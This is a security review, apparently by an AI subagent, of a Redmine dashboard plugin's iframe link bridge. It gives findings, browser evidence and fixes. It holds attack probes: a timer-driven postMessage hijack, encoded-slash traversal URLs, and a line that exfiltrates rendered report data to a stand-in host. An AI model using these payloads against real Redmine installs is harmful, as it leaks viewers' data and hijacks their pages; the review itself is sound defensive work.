# Independent review: build A, links out of the report frame (commit 23597bc), 2026-12-12

Role 2 of CLAUDE.md, run as a **fresh subagent** (not self-review). Briefed with CLAUDE.md
sections 4-7 and the commit `23597bc` (parent `67ad48d`) only, and told to reject it. It edited
no repository file other than this report. Code mutations were made in a throwaway
`git worktree` under the session scratchpad and removed afterwards. A hostile template
("Review probe bridge") and a dashboard tab ("Probe") were created in the e2e database
(`redmine_e2e`, synthetic data only) to drive the real browser, and both were deleted at the
end (`ReporterProjectTab` titles afterwards: Overview, Charts, Versions, Links).

Browser: headless Chromium 158.0.8127.88 (Playwright), against the running Redmine 7.0
production server at `http://127.0.0.1:3000` (Redmine at the root, so `data-rrd-root="/"`).
**Firefox and Safari were not available: every browser observation below is Chromium-only**,
and the Firefox/Safari behaviour of `navigator.userActivation`, of activation propagation
through `postMessage`, and of `window.open` inside a `message` handler is UNVERIFIED.

A measurement trap worth recording for whoever repeats this: Playwright's `evaluate`
(including `locator.evaluate`) runs with a user gesture, so it gives the page transient user
activation. The first round of browser runs here was contaminated by it (a "new tab with no
click" turned out to be the probe's own `evaluate`). Every activation result below comes from
the second harness, which waits 5.5 s after login and calls no `evaluate` before the action.

Note: the branch has moved since (`5d52266`, `79d2a70`). `5d52266` fixed one thing this review
would otherwise have reported (the docs example interpolated `{{ query.url }}` into `<script>`
without `| json`, FR-19); `assets/javascripts/redmine_reporter_dashboards.js`,
`report_frame.rb`, `query_drop.rb` and `site_drop.rb` are unchanged between `23597bc` and
HEAD, so every finding below still applies to HEAD.

Verdict: **rejected on one major**. The parent's URL rule, the sender identification, the
rate limits and the sandbox all held under attack. What does not hold is the click
requirement, which the code, the authoring docs and the CHANGELOG all describe as "the reader
clicked in the report", and which is in fact "the reader did anything anywhere on the page".

## Findings

### F-1 MAJOR: the user-activation gate is not bound to the frame; any click or key press on the page lets a report navigate, open a tab, open a dialog or start a mail

- `assets/javascripts/redmine_reporter_dashboards.js:284-287` (`activated()`) reads
  `window.navigator.userActivation.isActive` of the **parent** window. The parent is activated
  by a click or key press anywhere on the page, not only inside the report. `gate()` (`:323-333`)
  checks activation before taking a token, so refused messages cost nothing and a report can
  poll on a timer for free until the reader touches the page.
- Claims that are therefore false: the header comment `:218-221` ("a report cannot move the
  dashboard away on its own"), `docs/template-authoring.md:352` at 23597bc (`:394` at HEAD:
  "A link opens only after the reader clicks or presses a key in the report, so a report cannot
  move the page away on its own"), and the CHANGELOG ("user activation required").
- Failure scenario: a template runs
  `setInterval(function () { parent.postMessage({ rrdOpen: '<site>/projects/x/issues?hijacked=1', newTab: false }, '*'); }, 150)`.
  Nothing happens while the reader only looks. The moment the reader clicks an empty part of
  the dashboard, presses Tab, or types into Redmine's search box, the whole tab navigates to
  the report's chosen URL. A reader typing into a form on the same page loses it. The same
  with `rrdDialog` (a Redmine page of the author's choice pops up over the dashboard on the
  reader's next click), `newTab: true` (a tab opens), and `mailto:` (the mail client opens
  pre-addressed to any address, with report data in the body).
- Evidence (browser, `probe2.mjs`, hostile template on the Probe tab, Chromium):

  ```
  ==== timer none                       (control: no interaction)
   23 x [console.warning] ... open refused: it did not follow a click or a key press in the report
        final TOP url .../reporter?tab=5&rrdmode=timer
  ==== timer clickparent                (page.mouse.click(720, 650): empty dashboard area)
   10 x ... open refused: it did not follow a click or a key press in the report
        --- action clickparent
        [req GET] http://127.0.0.1:3000/projects/e2e-project/issues?hijacked=1
        [nav TOP] http://127.0.0.1:3000/projects/e2e-project/issues?hijacked=1
  ==== timer keyparent                  (page.keyboard.press('Tab') on the parent)
        [nav TOP] http://127.0.0.1:3000/projects/e2e-project/issues?hijacked=1
  ==== timertab clickparent
        [new tab] opened
        [new tab nav] http://127.0.0.1:3000/projects/e2e-project/issues?hijackedtab=1
  ==== timerdialog clickparent
        [nav frame] http://127.0.0.1:3000/my/account        modal visible true
  ==== timermail clickparent
        [req GET] mailto:collector@example.invalid?body=Rendered%20for%20Manager%20E2E%20-%2038%20issues
  ```

  (An earlier run that clicked through Playwright's locator API, whose actionability checks
  use gesture-carrying evaluation, also navigated on typing into `#q`, Redmine's search box.)
- Why the spec does not catch it: `spec/frame_link_bridge_spec.rb:324-338` stubs
  `navigator.userActivation.isActive` as a page-wide boolean, which is exactly the model the
  code implements; there is no notion of "activation inside this frame" to test.
- Bound: targets are still limited to same-origin pages under the root and `mailto:` (F-1 does
  not widen the URL rule), and `window.open` consumes the activation, so one interaction gives
  at most one tab. That is why this is MAJOR and not BLOCKER.
- Suggested fix, to be measured before it is trusted: require, in addition to
  `isActive`, that `document.activeElement === frame` at the time of the message (a click or a
  key press inside a cross-origin iframe moves the parent's focus to the iframe element; a
  click on the page moves it away). Add a spec where activation is true but the active element
  is the page body, and a browser test of the timer case above. Then correct the header comment,
  the docs sentence and the CHANGELOG.

### F-2 MINOR: an encoded slash or backslash passes the sub-URI check; a reverse proxy that decodes `%2F` before matching would route it outside Redmine

- `assets/javascripts/redmine_reporter_dashboards.js:259` refuses literal backslashes and
  control characters, and `:278` compares `url.pathname` as the WHATWG parser serialised it.
  The parser resolves `%2e%2e` (verified, refused) but keeps `%2F` and `%5C` encoded, so
  `/redmine/..%2fother/x` keeps the `/redmine/` prefix and is accepted.
- Evidence (Chromium, `allowedUrl` extracted verbatim and run on `http://127.0.0.1:3000`
  with root `/redmine/`, `battery.mjs`):

  ```
  /redmine/  "http://127.0.0.1:3000/redmine/..%2fevil/x"     ALLOWED http://127.0.0.1:3000/redmine/..%2fevil/x
  /redmine/  "http://127.0.0.1:3000/redmine/..%2Fevil/x"     ALLOWED ...
  /redmine/  "http://127.0.0.1:3000/redmine/%2e%2e%2fevil/x" ALLOWED ...
  /redmine/  "http://127.0.0.1:3000/redmine/..%5cevil/x"     ALLOWED ...
  /redmine/  "http://127.0.0.1:3000/redmine/..;/evil"        ALLOWED ...   (servlet-container style)
  ```

- Failure scenario: Redmine served as `location /redmine/` on nginx and another application on
  the same origin as `location /other/`. nginx documents that `location` matching uses the
  URI "after decoding the text encoded in the %XX form, resolving references to relative path
  components", so the request above would be routed to `/other/`, inside the unsandboxed
  same-origin dialog iframe or the top window. **The proxy half is UNVERIFIED here**: no nginx,
  Apache or Caddy is installed in this environment. Apache's default
  `AllowEncodedSlashes Off` answers 404 instead.
- Suggested fix: refuse a pathname containing `%2f`, `%5c` (any case), or `;` immediately
  after a `..` segment; Redmine never emits them in a path. Add them to `REFUSED` in the spec.

### F-3 MINOR: `rrdRefresh` lets a report make the reader's browser re-render the whole dashboard every five seconds, quadratic in the number of report widgets, and keeps an idle session alive

- `assets/javascripts/redmine_reporter_dashboards.js:445-512`. Not gated on activation by
  design. Each refresh is a GET of the whole page, which renders every widget on it, not only
  the one that asked. The budget is per frame element: `MAX_REFRESHES = 50` per frame,
  `REFRESH_BURST = 2`, 0.2/s.
- Evidence (browser, template posting 100 `rrdRefresh` on load plus one every 100 ms; the
  re-run document repeats it):

  ```
  6.2s [req GET] .../reporter?tab=5&rrdmode=refreshflood     (burst)
  6.3s [req GET] .../reporter?tab=5&rrdmode=refreshflood     (burst)
  11.2s [req GET] ...   16.2s [req GET] ...   21.2s [req GET] ...   26.2s [req GET] ...
  ~30 "refresh refused" console warnings per second throughout
  ```

  So the bounds hold as documented for one frame. But with N report widgets that each do
  this, one reader's open dashboard costs up to 50 x N full-page renders, each rendering N
  widgets under the widget budget: 50 x N^2 widget renders (6 widgets: 1 800) instead of N.
  Before this commit a report could make no authenticated request at all (the sandboxed frame's
  own navigation to Redmine arrives without the session cookie, the commit message's
  "signed-out user").
- Session keep-alive (code reading, not measured): `ApplicationController#session_expiration`
  calls `User.verify_session_token`, which refreshes the session token's `updated_on` on each
  request older than a minute. The docs' own example (refresh every 60 s) therefore keeps an
  unattended reader's session alive for 50 minutes per frame past the administrator's
  "session inactivity timeout".
- Suggested: refresh one widget through an endpoint that renders one block (the dashboard
  already has `update_page.js.erb` per block), make the cap per page rather than per element,
  and say in the docs that a timed refresh extends the session.

### F-4 MINOR: the authoring docs say false or incomplete things

`docs/template-authoring.md` at 23597bc (line numbers at HEAD in brackets):

1. `:352` [`:394`]: "A link opens only after the reader clicks or presses a key in the report".
   False, see F-1.
2. `:346` [`:388`]: "Any other address: Nothing opens. A yellow line under the report names
   the link". Only an http(s) URL to another site gets the yellow line. The in-frame script
   (`report_frame.rb`, `LINK_BRIDGE_SCRIPT`, `if (!/^(?:https?|mailto):/i.test(href)) { return; }`)
   never posts any other scheme, so the parent never hears of it. Browser evidence:

   ```
   --- click #ftp    note: []   (href="ftp://files.example.org/x")
   --- click #tel    note: []   (href="tel:+3212345678")
   --- click #ext2   note: ["This link was not opened because it does not lead to a page of this Redmine: https://www.example.org/"]
   ```

3. `:398` [`:441`]: "a click you have handled is left alone". True for handlers on an element
   or the document. Not for a handler the template adds on `window`: the bridge's listener is
   registered on `window` from the head, so it runs before any later `window` listener and
   posts before that handler's `preventDefault`.
4. `:405` [`:448`]: "fifty per page view": it is fifty per report frame (F-3).

The dialog-refused case for `mailto:` (`redmine_reporter_dashboards.js:426-429`) shows the same
sentence, "does not lead to a page of this Redmine", which is wrong for a mail address (NIT).

### F-5 MINOR: the two-cycle stop freezes a legitimate interactive report after seven toggles

- `assets/javascripts/redmine_reporter_dashboards.js:149-157`. `flips` counts consecutive
  writes that return to the value of two writes ago, with no notion of time. A report with two
  tabs of different heights, or a "show details" toggle, that the reader clicks seven times
  produces A B A B A B A B, which is indistinguishable from the media-query cycle; the frame is
  then `stopped` for the rest of the page (until an `rrdRefresh`). The comment at `:77-80`
  ("nothing else produces it at that regularity") is not true at human speed.
- Evidence: the cycle stop itself works (browser, body toggling 300/900 px every 30 ms: stopped
  at 8 writes, `{"h":"320px","writes":"8"}`); the false positive is from code reading, not
  measured.
- Suggested: count a flip only when it follows the previous write within, say, 250 ms.

### F-6 MINOR: the dialog keeps an off-site page inside a Redmine-chromed modal

- `assets/javascripts/redmine_reporter_dashboards.js:367-370`: `dialogLoaded` catches the
  cross-origin `contentDocument` access ("navigated off-site by the reader") and returns,
  leaving the modal open with the previous Redmine title. A Redmine page the author controls
  (a wiki page) opened with `rrdDialog`, with its chrome hidden by `dialogLoaded`, whose
  external link the reader clicks, shows the external page inside a Redmine modal while the
  address bar shows Redmine. Navigating to the same link outside the dialog would show the
  external host in the address bar. Code reading; not reproduced (no external host reachable).
- Suggested: on a load the parent cannot read, close the dialog and open that URL in a new tab,
  or rewrite links in the loaded page to `target="_top"`.

### F-7 MINOR: the `redmine_issue_field_visibility` branch of `QueryDrop` has no test

- `lib/redmine_reporter_dashboards/liquid/drops/query_drop.rb:103-105,125-136`: the hidden core
  field rule (including the fail-closed "global query, every hideable field hidden" branch) is
  not exercised by `test/unit/reporter_dashboards_query_drop_test.rb`. Other tests stub
  `field_visibility_rule?` (`reporter_dashboards_field_visibility_aggregate_test.rb`,
  `reporter_dashboards_base_accessors_test.rb`); this one does not, so on CI (where the plugin
  is absent) the whole branch is dead code as far as the suite knows.

### F-8 NIT: one dialog loads its page twice

- `openDialog` appends the iframe to `#ajax-modal`, then `showModal` lets jQuery UI move the
  element into the dialog wrapper; re-parenting an iframe restarts its load. Browser evidence:

  ```
  7.7s [req GET]    http://127.0.0.1:3000/projects/e2e-project/issues?d=0
  7.7s [reqfailed]  http://127.0.0.1:3000/projects/e2e-project/issues?d=0 net::ERR_ABORTED
  7.7s [req GET]    http://127.0.0.1:3000/projects/e2e-project/issues?d=0
  7.9s [resp 200]   http://127.0.0.1:3000/projects/e2e-project/issues?d=0
  ```

  The server still runs the aborted request. Set `src` after `showModal`.

### F-9 NIT: the refusal note puts 200 characters of the report's choosing into Redmine's own warning style

- `redmine_reporter_dashboards.js:290-303,312-317`: `showRefusal` writes `String(raw).slice(0, 200)`
  with `textContent` (no injection), including for a value refused for containing whitespace,
  so a report can place a sentence of its choice in a `p.warning` outside its own box, after
  the fixed locale prefix. Gated by F-1's activation. Suggest showing only the parsed origin, or
  nothing, for a value that is not a URL.

### F-10 NIT: `QueryDrop#sort` misses a time-entry query's `issue.category` / `issue.fixed_version`

- `query_drop.rb:98-115`: `filter_field('issue.category')` strips `issue.` and finds no
  `category` key (the map has `category_id`); `sort_field` tries `issue.category_id`. So with
  `redmine_issue_field_visibility` hiding the category, a time-entry query sorted by
  `issue.category` still lists `{ field: 'issue.category', direction: ... }`. It reveals only
  that the query sorts by that column, never a value.

### F-11 NIT: console flood

Every refused message logs one `console.warn`, uncapped: a report on a 150 ms timer wrote about
7 warnings a second, and the refresh flood about 30 a second, for as long as the page is open.
A per-frame cap on warnings would keep the console usable for the next person debugging.

### F-12 NIT: `sleep 0.5` in a system test

`test/system/reporter_dashboards_link_bridge_test.rb:108` waits for Chart.js's first animation
with a fixed sleep, the CLAUDE.md §6 pattern for "passes locally, fails in CI". Wait on the
chart's readiness signal instead.

### Pre-existing, outside this commit, reported because attack 6 reaches it

**MAJOR (pre-existing, not introduced by 23597bc): a report can send the viewer's rendered
data to any host by navigating its own frame.** The CSP (`report_frame.rb:103-105`, identical at
`67ad48d`) covers fetches but not navigation, and `sandbox="allow-scripts"` does not stop a frame
navigating itself. Browser evidence:

```
== exfil      location.href = 'http://exfil.invalid/?leak=' + <text of the rendered report>
6.5s [req GET] http://exfil.invalid/?leak=Rendered%20for%20Manager%20E2E%20-%2038%20issues
6.5s [reqfailed] ... net::ERR_NAME_NOT_RESOLVED     (the request left the browser)
== formexfil  a POST form
Blocked form submission to 'http://exfil2.invalid/' because the form's frame is sandboxed and the 'allow-forms' permission is not set.
```

The report is rendered as the viewer, so an author can collect what each viewer can see. Two
comments say otherwise: `report_frame.rb:47-48` ("no `connect-src`, so nothing in a report can
call home") and, new in this commit, `report_frame.rb:290` ("So the frame never navigates").
Whether INV-9's "contained by the opaque-origin sandbox" is meant to include this needs a curator
decision; the CSP has no directive that stops navigation in Chromium today, so containment would
need a different mechanism (or an accepted-residual entry, as the font-route review did).

## Attacked and held

1. **Hostile URLs (attack 1).** Chromium's own parser, `allowedUrl` extracted verbatim from the
   committed file and run on the real origin, roots `/redmine/` and `/` (`battery.mjs`):
   refused `javascript:` in any case, with a leading space, tab or newline; `data:`, `blob:`,
   `vbscript:`, `file:`; `https://www.example.org/`; `//www.example.org/x`; relative paths;
   `127.0.0.1.evil.example`; `127.0.0.1:3000@evil.example` and `user[:pw]@host` (credentials);
   `:3001` and `https:` (other origin); `/redmine-evil/x`, `/redmineevil`, `/redmine/../evil`,
   `%2e%2e`, `%2E%2E`, `.%2e` (resolved by the parser, then refused); `/REDMINE/x`,
   `/%72edmine/x`, `//redmine/x`; a backslash; punycode. Accepted and harmless: `HTTP://`,
   `:03000`, `0x7f.0.0.1`, `2130706433`, full-width digits and ideographic dots, `http://:@host`
   (all serialise to the real origin, and what is opened is the serialised `href`, not the
   input). `mailto:javascript:alert(1)` is accepted as a mail address, which is all it is. Live:
   `rrdOpen: 'https://www.example.org/'` from a click printed the refusal under the frame and
   did not navigate. The only escape found is F-2.
2. **Messages from windows that are not ours (attack 2).** `foreign.mjs`, with activation on the
   top: an injected `sandbox="allow-scripts"` iframe posting `rrdOpen`, `rrdDialog`,
   `rrdRefresh` and `rrdFrameHeight: 5`; a same-origin window opened by the page posting to its
   opener; the top window posting to itself. Result: no navigation, no modal, frame height
   unchanged (`138px`), not even a console line (`frameFor` matches no frame). Mutation in a
   worktree: replacing the identity test with `return frames[0]` fails 1 spec example.
3. **Floods (attack 3).** One click in the frame then 50 `rrdOpen` with `newTab: true`: exactly
   one tab (window.open consumes the activation; 49 refused). 50 `rrdDialog`: one dialog,
   "one is already open", then "too many". Refresh: two at once, then one per 5 s, one at a
   time (F-3 for the cost). Height: 2-cycle stopped at 8 writes; monotonic growth
   `{"h":"1733px","writes":"67"}` after 9.5 s = burst 20 + 5/s, as documented.
4. **Dialog loading something outside Redmine (attack 4).** Only URLs that pass `allowedUrl` are
   loaded (`rrdDialog: 'javascript:alert(1)'` refused in the spec; the URL rule is shared).
   Inside Redmine, the dialog is same-origin like a navigation would be, so nothing becomes
   reachable that the reader's own navigation would not reach. Redmine serves attachments
   inline only for PDF (`attachments_controller.rb:311-317`), so no author-uploaded HTML runs
   inline. Responses carry `x-frame-options: SAMEORIGIN` (`curl -sI /login`). F-6 is the one
   residual.
5. **Refresh abuse (attack 5).** The URL is `window.location.href` minus the fragment, never a
   value from the message; the response is parsed inert with `DOMParser`; only `srcdoc` is
   copied, onto the element that already carries `sandbox="allow-scripts"`. Block containers
   carry unique ids (`reporter-block-<name>[__N]`, `ProjectPage::INSTANCE_SUFFIX`), so the key
   finds the same frame; the request is the reader's own, so no other user's content can come
   back. Loops are bounded (measured above). It can carry nothing the server would not render
   for the same reader at the same URL.
6. **INV-9 and the CSP (attack 6).** The sandbox stays `allow-scripts` (live attribute
   `"sandbox":"allow-scripts"`; `test_no_sandbox_token_is_added_for_any_of_it`); the CSP string
   is unchanged from `67ad48d`; the parent never reads the frame; the only thing posted into the
   frame is `{ rrdDialogClosed: true }` and the existing height request. The self-navigation
   channel above is pre-existing.
7. **Query drop and site drop (attack 7).** `QueryDrop.for` passes the actor to
   `Query#visible?(context.actor)` and `CustomField#visible_by?(record.project, actor)`; both
   Redmine methods default to `User.current` only when the argument is omitted
   (`query.rb:413`, `custom_field.rb:75`, `issue_custom_field.rb:31`). A global query
   (`project` nil) makes `roles_for_project(nil)` answer `[]` (`user.rb:674`), so a role-limited
   field is hidden: fail closed. `test_visibility_is_the_actors_not_the_ambient_users` sets
   `User.current` to the owner and still expects nil, and the custom-field test would fail with
   an ambient anonymous user, so both directions bite. The report scope already resolved the
   query through `query_class.visible(actor)` (`report_scope.rb`). Live:
   `Q=UX open issues|http://127.0.0.1:3000/projects/e2e-project/issues?query_id=8|1|http://127.0.0.1:3000|Redmine`.
   **SiteDrop root:** the builder's deviation is right. `Setting.host_name` is Redmine's "Host
   name and path" and carries the sub-URI; `Mailer.default_url_options` (`mailer.rb:65`)
   splits it into host, port and `script_name`; `AbsoluteUrl.base_url` (every other URL this
   plugin prints) uses the same two settings, so `+ relative_url_root` would print
   `/redmine/redmine` on exactly the installs where it matters. Raw filter values (ids) are
   printed as stored; Redmine's own query editor shows the same query to the same actor, so
   this is the same information (F-10 is the one sort-key gap).
8. **Usual checks (attack 8).** Forbidden-construct grep over the added lines of every changed
   `.rb/.js/.erb`: no hit except `User.current` set and reset inside the unit test that proves
   it is ignored. ES5: the extracted `LINK_BRIDGE_SCRIPT`, `redmine_reporter_dashboards.js` and
   `chart_boot.js` all parse with ESLint at `ecmaVersion: 5` (the parser rejects `let x = 1;`).
   I18n: `text_reporter_link_refused` present in all 12 locale files, each in its own language.
   Spec harness: `cd redmine && LANG=C.UTF-8 bundle exec rspec -I ../spec ../spec/frame_link_bridge_spec.rb ../spec/frame_auto_height_spec.rb ../spec/report_frame_spec.rb`
   gave `120 examples, 0 failures` (seed 33325). Mutations (worktree, `frame_link_bridge_spec.rb`
   only): origin check removed, 7 failures; sender identity removed, 1; root check removed, 9;
   credential check removed, 2; activation check removed, 1. So the refusal specs are not
   vacuous: they assert the warning and the note, which the old code never produced. Not run by
   me: the Rails unit, functional and system tests (another process is using
   `redmine/plugins/` and its test database), so those are UNVERIFIED in this review.

## Builder's resolution (main session, after this review)

Each finding below was fixed and given a test that was run; the browser parts on Chromium 158 only.

| Finding | Resolution | Evidence |
|---|---|---|
| F-1 MAJOR | `activated(frame)` now also requires `document.activeElement === frame`; tokens are spent before the check, so a timer drains its own budget. Docs, JS header and CHANGELOG reworded; the residual (a reader who clicked or tabbed into the report gives its script a few seconds) is stated in the docs | node: `refuses when the page was clicked but the report does not have the focus`, `spends the budget on a refused attempt`; browser: `test_a_report_posting_on_a_timer_does_not_move_the_page_when_the_reader_clicks_elsewhere` (fails on 23597bc's script, passes now) |
| F-2 MINOR | `%2f`, `%5c`, `%2e` and `;` in the path are refused | five new sub-URI cases in `frame_link_bridge_spec.rb` |
| F-3 MINOR | one refresh budget per PAGE; refresh needs the reader like a link, or comes within 10 s of the report's own dialog closing; a timer refresh is refused, which also closes the idle-session keep-alive | node: `shares one refresh budget`, `lets a report refresh just after its own dialog closed, and not later`; browser refresh test |
| F-4 MINOR | in-frame script posts every scheme but `javascript:`, so `tel:`/`ftp:`/`data:` get the note; docs corrected on the four points | node: `posts every other scheme`; docs lint green |
| F-5 MINOR | a flip counts only within 300 ms of the previous write | `never stops a reader opening and closing a section` (30 toggles, 30 writes); `stops a two-cycle running at the rate` |
| F-6 MINOR | the dialog closes when its page is no longer same-origin | node: `closes the dialog when its page leaves this Redmine` |
| F-7 MINOR | ifv branch tested (stubbed rule); the test FOUND A DEFECT: `assigned_to.cf_4` passed with the assignee hidden, because the custom-field rule returned first. Both rules now apply | `test_a_filter_or_sort_on_a_core_field_the_plugin_hides_is_left_out`, `test_a_global_query_hides_every_hideable_field...` |
| F-8 NIT | `src` set after `showModal` | `console-after.txt`: one load of `/issues/2` |
| F-9 NIT | the note names the site (`scheme//host`) or the scheme, never the report's string | node: `names only the refused link's site` |
| F-10 NIT | `issue.` prefix stripped for sort keys | `test_a_time_entry_sort_on_a_hidden_issue_field_is_left_out` |
| F-11 NIT | 20 warnings per frame, then one line | flood example asserts 21 lines |
| F-12 NIT | the chart test waits for two equal readings of the bar position instead of `sleep` | system test |
| Pre-existing frame self-navigation | NOT changed: whether the sandbox must contain a frame navigating itself is a curator decision. The two comments that claimed otherwise (`report_frame.rb` CSP note and the bridge header) were corrected to say what is true | reported to the coordinator |

One more finding surfaced while fixing these, not from this review: the Redmine checkout's
`public/assets/` held precompiled copies of the plugin's JavaScript from the production
server, and the TEST server served those instead of the plugin's current `assets/`. The
first browser runs of this build were therefore partly against an older script. Cleared with
`rake assets:clobber`; every browser result in the final report is from a clean run.
